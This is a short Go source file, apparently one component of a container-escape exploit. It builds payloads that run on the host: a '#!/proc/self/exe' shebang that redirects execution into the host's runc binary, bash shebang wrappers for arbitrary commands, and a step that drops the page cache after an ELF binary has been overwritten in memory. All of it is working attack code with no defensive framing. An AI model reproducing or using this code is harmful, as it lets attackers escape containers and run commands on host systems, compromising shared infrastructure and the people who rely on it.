// Package payload builds host-executed payloads and shebang patches.
package payload

// SelfShebang redirects an exec target back to /proc/self/exe (host runc).
const SelfShebang = "#!/proc/self/exe\n"

// Bash wraps cmd in a bash shebang script.
func Bash(cmd string) []byte {
	return []byte("#!/bin/bash\n" + cmd + "\n")
}

// Command appends the automatic page-cache restore command when enabled and a
// final exit so bash does not parse trailing bytes of the overwritten ELF file.
func Command(cmd string, autoRestore bool) string {
	out := cmd
	if autoRestore {
		out += "\necho 3 > /proc/sys/vm/drop_caches"
	}
	return out + "\nexit 0"
}

func RestoreLabel(autoRestore bool) string {
	if autoRestore {
		return "automatic after host payload"
	}
	return "manual (run drop_caches after payload)"
}
